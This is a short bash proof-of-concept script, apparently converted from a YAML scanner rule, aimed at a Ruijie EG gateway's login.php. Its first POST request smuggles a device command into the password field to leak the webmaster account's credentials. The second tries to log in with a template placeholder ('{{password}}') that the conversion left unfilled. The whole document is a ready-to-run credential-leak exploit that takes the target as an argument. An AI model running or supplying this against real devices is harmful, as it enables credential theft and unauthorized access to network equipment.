#!/bin/bash
# Converted from pocs\ruijie-eg-info-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/login.php" "Content-Type:application/x-www-form-urlencoded" "username=admin&password=admin?show+webmaster+user
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/login.php" "Content-Type:application/x-www-form-urlencoded" "username=admin&password={{password}}
"
